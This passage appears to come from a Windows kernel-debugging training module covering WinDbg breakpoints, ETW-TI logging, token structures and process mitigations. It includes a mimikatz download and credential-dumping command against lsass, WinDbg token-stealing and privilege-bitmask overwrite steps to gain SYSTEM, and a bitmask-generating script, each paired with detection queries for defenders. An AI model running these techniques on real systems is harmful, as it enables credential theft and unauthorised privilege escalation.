NtAllocateVirtualMemory(0xffffffffffffffff, 0xffffde847a93e820, 0x0000000000000000, 0x0000000000001000, 0x4096, 0x258)
NtAllocateVirtualMemory(0xffffffffffffffff, 0xffffde847fd56638, 0x0000000000000000, 0x0000000000010000, 0x4096, 0x4)
NtAllocateVirtualMemory(0xffffffffffffffff, 0xffffde847fd56638, 0x0000000000000000, 0x0000000000003000, 0x4096, 0x260)
NtAllocateVirtualMemory(0xffffffffffffffff, 0xffffde847fd565e0, 0x0000000000000000, 0x0000000000004000, 0x4096, 0x2)
NtAllocateVirtualMemory(0xffffffffffffffff, 0xffffde847fd565e0, 0x0000000000000000, 0x0000000000001000, 0x4096, 0x258)
```

We now aim to be notified when a kernel routine is called and to identify which process made the call via a system call. To achieve this, we can use the `@$proc` global variable, which is a reference to the `EPROCESS` object of the current process (whose execution flow has transitioned to the kernel side).

```shell
1: kd> dx @$proc

@$proc                 : 0xffffce85400b6040 [Type: _EPROCESS *]
    [+0x000] Pcb              [Type: _KPROCESS]
    [+0x438] ProcessLock      [Type: _EX_PUSH_LOCK]
    [+0x440] UniqueProcessId  : 0x4 [Type: void *]
    [+0x448] ActiveProcessLinks [Type: _LIST_ENTRY]
    [+0x458] RundownProtect   [Type: _EX_RUNDOWN_REF]
    [+0x460] Flags2           : 0xd000 [Type: unsigned long]
    <SNIP>
```

The process PID is given by the `UniqueProcessId` member of `EPROCESS` (note that this is a pointer to the value). The member offset is `0x440`:

```shell
1: kd> dt _EPROCESS UniqueProcessId

nt!_EPROCESS
   +0x440 UniqueProcessId : Ptr64 Void
```

Thus, we can set a breakpoint on `NtCreateThreadEx`, for example, and retrieve the PID of the calling process by resolving the `@$proc+0x440` pointer using `poi()`:

```shell
0: kd> bp nt!NtCreateThreadEx ".printf \"NtCreateThreadEx called by PID: %d\\n\", poi(@$proc + 0x440); g"
```

In this way, we are notified of every PID that attempts to create a thread:

```shell
2: kd> g

NtCreateThreadEx called by PID: 4
NtCreateThreadEx called by PID: 11420
NtCreateThreadEx called by PID: 11420
NtCreateThreadEx called by PID: 2348
NtCreateThreadEx called by PID: 4
NtCreateThreadEx called by PID: 4
NtCreateThreadEx called by PID: 9772
```

We can also examine the [ETW (Event Tracing for Windows)](https://learn.microsoft.com/en-us/windows-hardware/drivers/devtest/event-tracing-for-windows--etw-) logging functions, specifically the [ETW-TI (Threat Intelligence)](https://jsecurity101.medium.com/uncovering-windows-events-b4b9db7eac54) related kernel routines, which generate events on the ETW-TI feed when a sensitive event occurs. These logging functions can be located using `x`:

```shell
2: kd> x nt!EtwTiLog*

fffff804`5dbd54a8 nt!EtwTiLogDriverObjectLoad (void)
fffff804`5db23bd8 nt!EtwTiLogDeviceObjectLoadUnload (void)
fffff804`5d756b84 nt!EtwTiLogInsertQueueUserApc (void)
fffff804`5db2270c nt!EtwTiLogReadWriteVm (void)
fffff804`5da7eaa8 nt!EtwTiLogMapExecView (void)
fffff804`5dc545f0 nt!EtwTiLogDriverObjectUnLoad (void)
fffff804`5dba2df8 nt!EtwTiLogSetContextThread (void)
fffff804`5dca2a0a nt!EtwTiLogProtectExecVm (EtwTiLogProtectExecVm)
fffff804`5dde4c84 nt!EtwTiLogSuspendResumeProcess (EtwTiLogSuspendResumeProcess)
fffff804`5db23d2c nt!EtwTiLogAllocExecVm (EtwTiLogAllocExecVm)
fffff804`5dca2ce4 nt!EtwTiLogSuspendResumeThread (EtwTiLogSuspendResumeThread)
```

Taking `EtwTiLogReadWriteVm` as an example, this function logs all read and write accesses or attempts to access a memory space, whether it is the memory space of the calling process itself or that of a remote process. The function signature is as follows:

```cpp
char __fastcall EtwTiLogReadWriteVm(
    int status,
    _KPROCESS *originProcess,
    _KPROCESS *targetProces,
    int mode,
    __int64 baseAddress,
    char copiedSize
)
```

In the following instance, we want to be notified of the identity of the calling process and the remote process when a read access is attempted. According to [Microsoft Docs](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights#:~:text=and%20WriteProcessMemory.-,PROCESS_VM_READ,-(0x0010)), read accesses can be identified by the `PROCESS_VM_READ` constant, which has a value of `0x10`. We can then check whether the mode parameter (the fourth parameter, i.e., `r9`) indicates a read operation by using the conditional operator `.if`. If so, the process object of the calling process and that of the target process are displayed:

```shell
1: kd> bp nt!EtwTiLogReadWriteVm ".if(@r9 == 0x10){.printf \"EtwTiLogReadWriteVm(0x%p,0x%p) \\n\",@rdx,@r8;};g"
```

Let's take `mimikatz.exe` as an example. We perform a credential dumping attack to extract the contents of the `lsass.exe` process:

```powershell
C:\htb> wget https://github.com/ParrotSec/mimikatz/raw/refs/heads/master/x64/mimikatz.exe -O mimikatz.exe

C:\htb> .\mimikatz.exe
<SNIP>

mimikatz # sekurlsa::logonpasswords
```

We will be immediately notified that a request for read access to a process's memory space has been made:

```shell
2: kd> g

EtwTiLogReadWriteVm(0xffffce85416c80c0,0xffffce8546c59080)
EtwTiLogReadWriteVm(0xffffce85416c80c0,0xffffce8546c59080)
EtwTiLogReadWriteVm(0xffffce85416c80c0,0xffffce8546c59080)
EtwTiLogReadWriteVm(0xffffce85416c80c0,0xffffce8546c59080)
```

We can then retrieve the names of the source and destination processes from the `ImageFileName` field in `EPROCESS`:

```shell
1: kd> dt _EPROCESS 0xffffce85416c80c0 ImageFileName

nt!_EPROCESS
   +0x5a8 ImageFileName : [15]  "mimikatz.exe"


1: kd> dt _EPROCESS 0xffffce8546c59080 ImageFileName

nt!_EPROCESS
   +0x5a8 ImageFileName : [15]  "lsass.exe"
```

We can see that it is `mimikatz.exe` that is requesting read access to `lsass.exe`'s memory space.


# Process Privileges & Mitigations

---

## Manipulating & Hunting Privileges 

Each process object representation in the Windows kernel has its own token, which defines the privileges of the process it represents. This token is stored in the `Token` member of `EPROCESS` and is of type `EX_FAST_REF`:

```shell
lkd> dt _EPROCESS Token

ntdll!_EPROCESS
	+0x4b8 Token : _EX_FAST_REF


lkd> dt _EX_FAST_REF

ntdll!_EX_FAST_REF
   +0x000 Object           : Ptr64 Void
   +0x000 RefCnt           : Pos 0, 4 Bits
   +0x000 Value            : Uint8B
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The <code>EX_FAST_REF</code> structure efficiently stores an object reference along with extra flags or a small reference count in its lower bits. It combines a pointer to the object with additional information. It is commonly used in the Windows kernel for managing references to objects where performance is critical.</p>
    </div>
</div>

However, the real representation of a token is the ``nt!_TOKEN`` structure:

```shell
lkd> dt _TOKEN

nt!_TOKEN
   +0x000 TokenSource      : _TOKEN_SOURCE
   +0x010 TokenId          : _LUID
   +0x018 AuthenticationId : _LUID
   +0x020 ParentTokenId    : _LUID
   +0x028 ExpirationTime   : _LARGE_INTEGER
   +0x030 TokenLock        : Ptr64 _ERESOURCE
   +0x038 ModifiedId       : _LUID
   +0x040 Privileges       : _SEP_TOKEN_PRIVILEGES
   <SNIP>
```

Here are some of the main elements described by a process token:

- `User Identity (SID)`: The Security Identifier (SID) of the user associated with the process. It uniquely identifies a user or a group within the system. This element is described by the `UserAndGroups` and `UserAndGroupCount` members of  `nt!_TOKEN`.

- `Groups (Group SIDs)`: The SIDs of the groups to which the user belongs. Groups can grant additional privileges or impose restrictions. This element is also described by the `UserAndGroups` member.

- `Privileges`: The privileges (or special rights) that the process can have, such as the ability to shut down the system, load drivers, or change the system clock. This element is described by the `Privileges` member.

- `DACL (Discretionary Access Control List)`: A list that specifies discretionary access permissions to objects. It indicates who has the right to access the object and with what types of permissions the process has. This element is described by the `DefaultDacl` member.

Tokens are highly sought after by malware and rootkits to elevate their privileges within the environment in which they operate. They primarily utilize a technique known as [Token Stealing](https://www.solomonsklash.io/stealing-tokens-with-malicious-driver.html). This method involves assigning to a process the token of another process that possesses higher privileges, typically the SYSTEM process whose PID is 4. By acquiring this token, a process immediately gains the same rights and privileges as the SYSTEM process.

```shell
C:\htb> tasklist /fi "imagename eq System"

Image Name                PID      Session Name     Session Num Usage
========================= ======== ================ =========== ============
System                           4 Services                   0       144 Ko
```

This technique is also employed by malware that exploits vulnerable drivers, offering kernel-mode read and write primitives from user-mode. We will see how we can reproduce this method using WinDbg and simulate the steps that a rootkit would take to assign SYSTEM privileges to a freshly created PowerShell session.

First, we start by locating the `EPROCESS` object of the SYSTEM process within the kernel. As we said, the PID of the SYSTEM process is always 4. We set the verbosity level to 1 in order to obtain the process token address:

```shell
lkd> !process 4 1

Searching for Process with Cid == 4
PROCESS ffffdb0419702080
    SessionId: none  Cid: 0004    Peb: 00000000  ParentCid: 0000
    DirBase: 001ad002  ObjectTable: ffffc5014b688c40  HandleCount: 4461.
    Image: System
    VadRoot ffffdb041968dd30 Vads 6 Clone 0 Private 22. Modified 1119049. Locked 0.
    DeviceMap ffffc5014b647a80
    Token                             ffffc5014b6104a0
	<SNIP>
```

The token address is `ffffc5014b6104a0`. Given its membership of the system's most privileged built-in system account, namely `NT AUTHORIY\SYSTEM`, the SYSTEM process in Windows possesses a robust set of privileges essential for its core functions as the operating system's cornerstone.  Details about a token can be obtained using the `!token` command followed by the token address:

```shell
lkd> !token <Token Address>
```

In the following example, we're looking at the privileges of the SYSTEM process, which has almost all privileges:

```shell
lkd> !token ffffc5014b6104a0

<SNIP>
Privs: 
 02 0x000000002 SeCreateTokenPrivilege            Attributes - 
 03 0x000000003 SeAssignPrimaryTokenPrivilege     Attributes - 
 04 0x000000004 SeLockMemoryPrivilege             Attributes - Enabled Default 
 05 0x000000005 SeIncreaseQuotaPrivilege          Attributes - 
 07 0x000000007 SeTcbPrivilege                    Attributes - Enabled Default 
 08 0x000000008 SeSecurityPrivilege               Attributes - 
 09 0x000000009 SeTakeOwnershipPrivilege          Attributes - 
 10 0x00000000a SeLoadDriverPrivilege             Attributes - 
 11 0x00000000b SeSystemProfilePrivilege          Attributes - Enabled Default 
 12 0x00000000c SeSystemtimePrivilege             Attributes - 
 13 0x00000000d SeProfileSingleProcessPrivilege   Attributes - Enabled Default 
 14 0x00000000e SeIncreaseBasePriorityPrivilege   Attributes - Enabled Default 
 15 0x00000000f SeCreatePagefilePrivilege         Attributes - Enabled Default 
 16 0x000000010 SeCreatePermanentPrivilege        Attributes - Enabled Default 
 17 0x000000011 SeBackupPrivilege                 Attributes - 
 18 0x000000012 SeRestorePrivilege                Attributes - 
 19 0x000000013 SeShutdownPrivilege               Attributes - 
 20 0x000000014 SeDebugPrivilege                  Attributes - Enabled Default 
 21 0x000000015 SeAuditPrivilege                  Attributes - Enabled Default 
 22 0x000000016 SeSystemEnvironmentPrivilege      Attributes - 
 23 0x000000017 SeChangeNotifyPrivilege           Attributes - Enabled Default 
 25 0x000000019 SeUndockPrivilege                 Attributes - 
 28 0x00000001c SeManageVolumePrivilege           Attributes - 
 29 0x00000001d SeImpersonatePrivilege            Attributes - Enabled Default 
 30 0x00000001e SeCreateGlobalPrivilege           Attributes - Enabled Default 
 31 0x00000001f SeTrustedCredManAccessPrivilege   Attributes - 
 32 0x000000020 SeRelabelPrivilege                Attributes - 
 33 0x000000021 SeIncreaseWorkingSetPrivilege     Attributes - Enabled Default 
 34 0x000000022 SeTimeZonePrivilege               Attributes - Enabled Default 
 35 0x000000023 SeCreateSymbolicLinkPrivilege     Attributes - Enabled Default 
 36 0x000000024 SeDelegateSessionUserImpersonatePrivilege  Attributes - Enabled Default 
<SNIP>
```

Now, let's look at how to elevate the privileges of a PowerShell session by assigning it the SYSTEM process token. Let's create a new PowerShell session and get its PID:

```powershell
PS C:\htb> $pid
11412
```

We display information about the process with PID `11412` at verbosity level 1 which allows us to obtain the token address:

```shell
lkd> !process 0n11412 1

Searching for Process with Cid == 2c94
PROCESS ffffdb042d307080
    SessionId: 1  Cid: 2c94    Peb: 372893f000  ParentCid: 18c4
    DirBase: 2bc1ec002  ObjectTable: ffffc5015f86cd80  HandleCount: 607.
    Image: powershell.exe
    VadRoot ffffdb042d7e19b0 Vads 279 Clone 0 Private 7560. Modified 102. Locked 3.
    DeviceMap ffffc50152870110
    Token                             ffffc501607ac770
	<SNIP>
```

The PowerShell session privilege set is very restricted. Among the listed privileges, only `SeChangeNotifyPrivilege` is enabled and set by default:

```shell
lkd> !token ffffc501607ac770

<SNIP>
Privs: 
 19 0x000000013 SeShutdownPrivilege               Attributes - 
 23 0x000000017 SeChangeNotifyPrivilege           Attributes - Enabled Default 
 25 0x000000019 SeUndockPrivilege                 Attributes - 
 33 0x000000021 SeIncreaseWorkingSetPrivilege     Attributes - 
 34 0x000000022 SeTimeZonePrivilege               Attributes -
<SNIP>
```

The `Token` member is located at offset `0x4b8` within the `EPROCESS` structure:

```shell
lkd> dt _EPROCESS ffffdb042d307080 Token

nt!_EPROCESS
   +0x4b8 Token : _EX_FAST_REF
```

Note: This is true for this version of Windows 10. This offset could be different in other versions of Windows. 

Let's display the details of the `EX_FAST_REF` structure at the `Token` member offset. The `Object` address here is that of the `nt!_TOKEN` object:

```shell
lkd> dt _EX_FAST_REF ffffdb042d307080+0x4b8

nt!_EX_FAST_REF
   +0x000 Object           : 0xffffc501`607ac77c Void
   +0x000 RefCnt           : 0y1100
   +0x000 Value            : 0xffffc501`607ac77c
```

Now, let's overwrite the token of the PowerShell's `EPROCESS` object with the SYSTEM token using `eq`. Be sure to set the less significant byte of the address to `0`:

```shell
lkd> eq ffffdb042d307080+0x4b8 ffffc5014b6104a0
```

We can see that the token of the `powershell.exe` process has been successfully overwritten and replaced by the SYSTEM process's token:

```shell
lkd> !process 2c94 1

Searching for Process with Cid == 2c94
PROCESS ffffdb042d307080
    SessionId: 1  Cid: 2c94    Peb: 372893f000  ParentCid: 18c4
    DirBase: 2bc1ec002  ObjectTable: ffffc5015f86cd80  HandleCount: 650.
    Image: powershell.exe
    VadRoot ffffdb042d7e19b0 Vads 280 Clone 0 Private 7589. Modified 102. Locked 3.
    DeviceMap ffffc50152870110
    Token                             ffffc5014b6104a0  <--- New token
    <SNIP>
```

As we can now see our PowerShell session has passed under the control of the built-in `NT AUTHORITY\SYSTEM` system account, granting us the highest level of privileges:

```powershell
PS C:\htb> whoami

nt authority\system
```

From a defensive perspective, we're interested in identifying the artifacts that have exploited this technique to elevate their privileges in user mode. To do this, we'll search for all abnormal processes with the same token as the SYSTEM process. Since the less significant byte of the token's address is always zero, the expression `Where(p => (p.Token.Object & 0xfffffffffffffff0) == 0xffffc5014b6104a0)` masks the less significant byte of each process's token address and ensures that it matches the specified SYSTEM token address. The first command uses `FromListEntry` to retrieve a collection of all active processes and stores them in the `@$processList` variable:

```shell
6: kd> dx @$processList = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)&(nt!PsActiveProcessHead), "nt!_EPROCESS", "ActiveProcessLinks")

    [0x0]            [Type: _EPROCESS]
    [0x1]            [Type: _EPROCESS
    <SNIP>


lkd> dx -g @$processList.Where( p => (p.Token.Object & 0xfffffffffffffff0) == 0xffffc5014b6104a0).Select(p => new {ProcessName = (char*)p.ImageFileName, Token = p.Token.Value})

===============================================================================
=          = (+) ProcessName                          = Token                 =
===============================================================================
= [0x0]    - 0xffffdb0419702628 : "System"            - 0xffffc5014b6104a5    =
= [0x1]    - 0xffffdb042d307628 : "powershell.exe"    - 0xffffc5014b6104ad    =
===============================================================================
```

We deduce that a privilege escalation has been performed using the token stealing method, which abnormally possesses the SYSTEM token.

Now that we've seen how the token stealing technique works and how to detect it let's focus on another, more discreet privilege escalation vector. Instead of modifying the token itself, this method directly grants the necessary privileges to the attacker.  

The token information can be retrieved from the `nt!_TOKEN` structure. We'll specifically target the `Privileges` field, which is of type `_SEP_TOKEN_PRIVILEGES` and is located at offset `0x040`:

```shell
lkd> dt nt!_TOKEN ffffc5014b6104a0 Privileges

   +0x040 Privileges       : _SEP_TOKEN_PRIVILEGES
```

The `_SEP_TOKEN_PRIVILEGES` kernel structure is used to manage the privileges associated with a token. It uses bitmasks to represent the state of multiple privileges efficiently. Here's a breakdown of the structure and the bitmask logic:

```shell
lkd> dt nt!_SEP_TOKEN_PRIVILEGES ffffc5014b6104a0+0x040
   
   +0x000 Present          : 0x00000006`02880000
   +0x008 Enabled          : 0x800000
   +0x010 EnabledByDefault : 0x40800000
```

It holds tree members:

- `Present`: A 64-bit bitmask indicating which privileges are present in the token.
    
- `Enabled`: A 32-bit bitmask indicating which privileges are currently enabled.
    
- `EnabledByDefault`: A 32-bit bitmask indicating which privileges are enabled by default.

Each bit in these 32/64-bit integers represents a specific privilege, with the bit's position corresponding to a privilege identifier. A bit set to `1` indicates that the associated privilege is enabled.  

To check whether a privilege is present in these bitmasks, we perform a bitwise `AND` operation between the bitmask and `1 << PrivilegeID`. This operation isolates the bit corresponding to the privilege ID, allowing us to determine if it is enabled.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">We can refer to the <a href="https://learn.microsoft.com/en-us/windows/win32/secauthz/privilege-constants"> Microsoft Documentation </a> for more details on Windows process privileges. </p>
    </div>
</div>

Following this logic, let's build a small Python script to automate the extraction of privileges associated with the three bitmasks and test it on the bitmasks of the token with the highest privileges - the SYSTEM process token. We'll focus on enabled and enabled-by-default privileges. Each privilege has a unique ID, which we can find in the [Win32 Documentation](https://learn.microsoft.com/en-us/windows/win32/wmisdk/privilege-constants).

```python
privileges = {
    2: "SeCreateTokenPrivilege",
    3: "SeAssignPrimaryTokenPrivilege",
    4: "SeLockMemoryPrivilege",
    5: "SeIncreaseQuotaPrivilege",
    6: "SeMachineAccountPrivilege",
    7: "SeTcbPrivilege",
    8: "SeSecurityPrivilege",
    9: "SeTakeOwnershipPrivilege",
    10: "SeLoadDriverPrivilege",
    11: "SeSystemProfilePrivilege",
    12: "SeSystemtimePrivilege",
    13: "SeProfileSingleProcessPrivilege",
    14: "SeIncreaseBasePriorityPrivilege",
    15: "SeCreatePagefilePrivilege",
    16: "SeCreatePermanentPrivilege",
    17: "SeBackupPrivilege",
    18: "SeRestorePrivilege",
    19: "SeShutdownPrivilege",
    20: "SeDebugPrivilege",
    21: "SeAuditPrivilege",
    22: "SeSystemEnvironmentPrivilege",
    23: "SeChangeNotifyPrivilege",
    24: "SeRemoteShutdownPrivilege"
    25: "SeUndockPrivilege",
    26: "SeSyncAgentPrivilege",
    27: "SeEnableDelegationPrivilege",
    28: "SeManageVolumePrivilege",
    29: "SeImpersonatePrivilege",
    30: "SeCreateGlobalPrivilege",
    31: "SeTrustedCredManAccessPrivilege",
    32: "SeRelabelPrivilege",
    33: "SeIncreaseWorkingSetPrivilege",
    34: "SeTimeZonePrivilege",
    35: "SeCreateSymbolicLinkPrivilege",
    36: "SeDelegateSessionUserImpersonatePrivilege"
}

# We specify the bitmasks we obtained with dt nt!_SEP_TOKEN_PRIVILEGES ffffa80332582870+0x040

present = 0x0000001ff2ffffbc
enabled = 0x0000001e60b1e890
enabled_by_default = 0x0000001e60b1e890

print("Privileges:")
for i in range(64):
    if present & (1 << i):
        status = []
        if enabled & (1 << i):
            status.append("Enabled")
        if enabled_by_default & (1 << i):
            status.append("EnabledByDefault")
        if i in privileges:
            print(f"{privileges[i]}: {' | '.join(status)}")	
```

The script successfully resolves the privileges associated with the SYSTEM token:

![Command and disassembly windows displaying a list of privileges with attributes. Privileges include SeCreateTokenPrivilege, SeAssignPrimaryTokenPrivilege, and others, with some marked as "Enabled" and "EnabledByDefault." Authentication ID and impersonation level are shown.](images/module-300-049.png)

Now, let's put ourselves in the shoes of an attacker who has gained write access to the kernel from user mode due to a vulnerable driver looking to obtain specific privileges without modifying their artifact's token. To achieve this, we'll write a second Python script to generate the appropriate bitmasks for the desired privileges. We'll then use these generated bitmasks to replace the original ones, granting privilege escalation without directly altering the token.  

Let's suppose we're interested in the following set of privileges:

```text
SeLockMemoryPrivilege
SeTcbPrivilege
SeDebugPrivilege
SeAuditPrivilege
SeChangeNotifyPrivilege
SeImpersonatePrivilege
SeCreateGlobalPrivilege
SeIncreaseWorkingSetPrivilege
SeTimeZonePrivilege
SeCreateSymbolicLinkPrivilege
SeDelegateSessionUserImpersonatePrivilege
```

We can then craft a Python script to generate the corresponding bitmasks for the set of privileges we seek to obtain, ensuring that the same bitmask is assigned to the three members of `_SEP_TOKEN_PRIVILEGES`:

```python
def generate_privilege_bitmask(interested_privileges):

    present_mask = 0
    enabled_mask = 0
    enabled_by_default_mask = 0

    privileges = {
        2: "SeCreateTokenPrivilege",
        3: "SeAssignPrimaryTokenPrivilege",
        4: "SeLockMemoryPrivilege",
        5: "SeIncreaseQuotaPrivilege",
        6: "SeMachineAccountPrivilege",
        7: "SeTcbPrivilege",
        8: "SeSecurityPrivilege",
        9: "SeTakeOwnershipPrivilege",
        10: "SeLoadDriverPrivilege",
        11: "SeSystemProfilePrivilege",
        12: "SeSystemtimePrivilege",
        13: "SeProfileSingleProcessPrivilege",
        14: "SeIncreaseBasePriorityPrivilege",
        15: "SeCreatePagefilePrivilege",
        16: "SeCreatePermanentPrivilege",
        17: "SeBackupPrivilege",
        18: "SeRestorePrivilege",
        19: "SeShutdownPrivilege",
        20: "SeDebugPrivilege",
        21: "SeAuditPrivilege",
        22: "SeSystemEnvironmentPrivilege",
        23: "SeChangeNotifyPrivilege",
        24: "SeRemoteShutdownPrivilege",
        25: "SeUndockPrivilege",
        26: "SeSyncAgentPrivilege",
        27: "SeEnableDelegationPrivilege",
        28: "SeManageVolumePrivilege",
        29: "SeImpersonatePrivilege",
        30: "SeCreateGlobalPrivilege",
        31: "SeTrustedCredManAccessPrivilege",
        32: "SeRelabelPrivilege",
        33: "SeIncreaseWorkingSetPrivilege",
        34: "SeTimeZonePrivilege",
        35: "SeCreateSymbolicLinkPrivilege",
        36: "SeDelegateSessionUserImpersonatePrivilege"
    }

    for privilege in interested_privileges:
        if privilege in privileges.values():
            privilege_value = next(key for key, value in privileges.items() if value == privilege)
            present_mask |= (1 << privilege_value)
            enabled_mask |= (1 << privilege_value)
            enabled_by_default_mask |= (1 << privilege_value)

    return present_mask, enabled_mask, enabled_by_default_mask

needed_privileges = [
    "SeLockMemoryPrivilege",
    "SeTcbPrivilege",
    "SeDebugPrivilege",
    "SeAuditPrivilege",
    "SeChangeNotifyPrivilege",
    "SeImpersonatePrivilege",
    "SeCreateGlobalPrivilege",
    "SeIncreaseWorkingSetPrivilege",
    "SeTimeZonePrivilege",
    "SeCreateSymbolicLinkPrivilege",
    "SeDelegateSessionUserImpersonatePrivilege"
]

present, enabled, enabled_by_default = generate_privilege_bitmask(needed_privileges)

print(f"Present bitmask: 0x{present:x}")
print(f"Enabled bitmask: 0x{enabled:x}")
print(f"EnabledByDefault bitmask: 0x{enabled_by_default:x}")
```

The script generates the appropriate bitmasks, which are identical for the three members of `_SEP_TOKEN_PRIVILEGES`:

```powershell
C:\htb> python3 GenerateTokenBitmask.py

Present bitmask: 0x1e60b00090
Enabled bitmask: 0x1e60b00090
EnabledByDefault bitmask: 0x1e60b00090
```

Now let's replace the `Present` and `Enabled` fields with the appropriate bitmasks:

```shell
lkd> eq ffffc501640f18f0+0x040 0x1e60b00090
lkd> eq ffffc501640f18f0+0x040+0x08 0x1e60b00090
```

We successfully obtained the privileges we wanted, and the token remained intact:

![Command output showing user privileges with attributes marked as "Enabled," including SeLockMemoryPrivilege and SeDebugPrivilege. Authentication ID and impersonation level are displayed. Right side shows whoami /priv command output listing privileges in French.](images/module-300-050.png)

From a defensive approach, we need to resonate based on the privileges assigned to processes: we need to be able to search for processes with specific privileges. Let's start by searching for all processes with a token whose enabled privilege bitmask corresponds to `0x1e60b00090`. This query will enable us to obtain all processes that have assigned themselves the SYSTEM process privilege bitmask without stealing its token:

```shell
lkd> dx -g @$processList.Where( p => (*(nt!_TOKEN*)(p.Token.Object & 0xfffffffffffffff0)).Privileges.Enabled == 0x1e60b00090).Select(p => new {ProcessName = (char*)p.ImageFileName, Token = p.Token.Value, Privileges_Enabled = (*(nt!_TOKEN*)(p.Token.Object)).Privileges.Enabled})

====================================================================================================
=          = (+) ProcessName                          = Token                 = Privileges_Enabled =
====================================================================================================
= [0x0]    - 0xffffdb042dbf4628 : "powershell.exe"    - 0xffffc501640f18f7    - 0x4080000000       =

```

We can then search for processes with specific privileges, taking as an example the `SeDebugPrivilege` whose ID is 20 and which is much appreciated by malware/attackers:

```shell
lkd> dx -g @$processList.Where( p => ((*(nt!_TOKEN*)(p.Token.Object & 0xfffffffffffffff0)).Privileges.Enabled & (1 << 20))).Select(p => new {ProcessName = (char*)p.ImageFileName})

========================================================
=           = (+) ProcessName                          =
========================================================
= [0x0]     - 0xffffdb0419702628 : "System"            =
= [0x1]     - 0xffffdb0421f2d8a8 : "smss.exe"          =
= [0x2]     - 0xffffdb04223bc6e8 : "csrss.exe"         =
= [0x3]     - 0xffffdb0422784628 : "wininit.exe"       =
= [0x4]     - 0xffffdb04227de6e8 : "csrss.exe"         =
= [0x5]     - 0xffffdb04228588e8 : "services.exe"      =
= [0x6]     - 0xffffdb042287d628 : "winlogon.exe"      =
= [0x7]     - 0xffffdb0422398628 : "lsass.exe"         =
= [0x8]     - 0xffffdb04228c6628 : "svchost.exe"       =
<SNIP>
```

Same with `SeImpersonatePrivilege` whose ID is 29:

```shell
lkd> dx -g @$processList.Where( p => ((*(nt!_TOKEN*)(p.Token.Object & 0xfffffffffffffff0)).Privileges.Enabled & (1 << 29))).Select(p => new {ProcessName = (char*)p.ImageFileName})

========================================================
=           = (+) ProcessName                          =
========================================================
= [0x0]     - 0xffffdb0419702628 : "System"            =
= [0x1]     - 0xffffdb0421f2d8a8 : "smss.exe"          =
= [0x2]     - 0xffffdb04223bc6e8 : "csrss.exe"         =
= [0x3]     - 0xffffdb0422784628 : "wininit.exe"       =
= [0x4]     - 0xffffdb04227de6e8 : "csrss.exe"         =
<SNIP>
```

Finally, we want to search for processes with `SeProfileSingleProcessPrivilege` enabled and `SeEnableDelegationPrivilege` disabled:

```shell
lkd> dx -g @$processList.Where( p => ((*(nt!_TOKEN*)(p.Token.Object & 0xfffffffffffffff0)).Privileges.Enabled & (1 << 13)) && !((*(nt!_TOKEN*)(p.Token.Object & 0xfffffffffffffff0)).Privileges.Enabled & (1 << 27))).Select(p => new {ProcessName = (char*)p.ImageFileName})

========================================================
=           = (+) ProcessName                          =
========================================================
= [0x0]     - 0xffff810f59aed628 : "System"            =
= [0x1]     - 0xffff810f6286e5e8 : "smss.exe"          =
= [0x2]     - 0xffff810f6267e628 : "csrss.exe"         =
= [0x3]     - 0xffff810f642218e8 : "services.exe"      =
= [0x4]     - 0xffff810f6267f628 : "lsass.exe"         =
<SNIP>
```

---

#### Process Mitigations

Process mitigations are security measures to protect systems against binary exploitation attacks. Examples include [Address Space Layout Randomization (ASLR)](https://en.wikipedia.org/wiki/Address_space_layout_randomization), [Data Execution Prevention (DEP)](https://en.wikipedia.org/wiki/Executable-space_protection#Windows), and [Control Flow Guard (CFG)](https://learn.microsoft.com/en-us/windows/win32/secbp/control-flow-guard). The Microsoft Documentation provides a detailed explanation of the different types of [Exploit Mitigations](https://learn.microsoft.com/en-us/defender-endpoint/customize-exploit-protection#exploit-protection-mitigations). It is recommended to familiarize ourselves with them.

The flags indicating which mitigations are enabled for a specific process are listed in three members of its `EPROCESS` structure, namely `MitigationFlagsValues`, `MitigationFlags2Values`, and `MitigationFlags3Values`:

```shell
lkd> dt _EPROCESS MitigationFlags*

nt!_EPROCESS
   +0x9d0 MitigationFlags : Uint4B
   +0x9d0 MitigationFlagsValues : <anonymous-tag>
   +0x9d4 MitigationFlags2 : Uint4B
   +0x9d4 MitigationFlags2Values : <anonymous-tag>
   +0xa30 MitigationFlags3 : Uint4B
   +0xa30 MitigationFlags3Values : <anonymous-tag>
```

In the following example, we want to check if [Control-Flow Guard](https://learn.microsoft.com/en-us/windows/win32/secbp/control-flow-guard) (CFG) is enabled for a `powershell.exe` process:

```shell
lkd> dt _EPROCESS ffff8002c5415080 

MitigationFlagsValues.ControlFlowGuardEnabled
nt!_EPROCESS
   +0x9d0 MitigationFlagsValues                         : 
      +0x000 ControlFlowGuardEnabled                       : 0y1
```

[Get-ProcessMitigation](https://learn.microsoft.com/en-us/powershell/module/processmitigations/get-processmitigation?view=windowsserver2022-ps) is a PowerShell command that will provide the activation status of one or more mitigations for a specific process. We display the activation status of mitigations for a `powershell.exe` process whose PID is 19808:

```powershell
PS C:\Users\admin> Get-ProcessMitigation -Id 19808

ProcessName                      : powershell
Source                           : Running Process
Id                               : 19808

DEP:
    Enable                             : ON
    EmulateAtlThunks                   : ON

ASLR:
    BottomUp                           : ON
    ForceRelocateImages                : OFF
    RequireInfo                        : OFF
    HighEntropy                        : ON

StrictHandle:
    Enable                             : OFF

System Call:
    DisableWin32kSystemCalls           : OFF
    Audit                              : OFF
    DisableFsctlSystemCalls            : OFF
    AuditFsctlSystemCalls              : OFF
<SNIP>
```

The information contained in the structures holding the mitigation activation flags informs the activation status of a particular mitigation. Here, we can see with WinDbg and `Get-ProcessMitigation` that CFG is enabled for the PowerShell process:

![Command output showing \_EPROCESS structure with ControlFlowGuardEnabled set to 0y1. Right side displays CFG settings with "Enable" set to ON, and other options like SuppressExports and StrictControlFlowGuard set to OFF.](images/module-300-051.png)

The displayed values represent individual bits in a bitmask stored under the `MitigationFlagsValues` field of the `EPROCESS` structure. Each bit in this 32-bit field corresponds to a specific mitigation flag, indicating its activation state:

```shell
lkd> dt _EPROCESS ffff810f7a52b080 MitigationFlagsValues
nt!_EPROCESS
   
   +0x9d0 MitigationFlagsValues : <anonymous-tag>

lkd> dx -id 0,0,ffff810f7a52b080 -r1 (*((ntkrnlmp!_EPROCESS *)0xffff810f7a52b080)).MitigationFlagsValues

    [+0x000 ( 0: 0)] ControlFlowGuardEnabled : 0x1 [Type: unsigned long]
    [+0x000 ( 1: 1)] ControlFlowGuardExportSuppressionEnabled : 0x0 [Type: unsigned long]
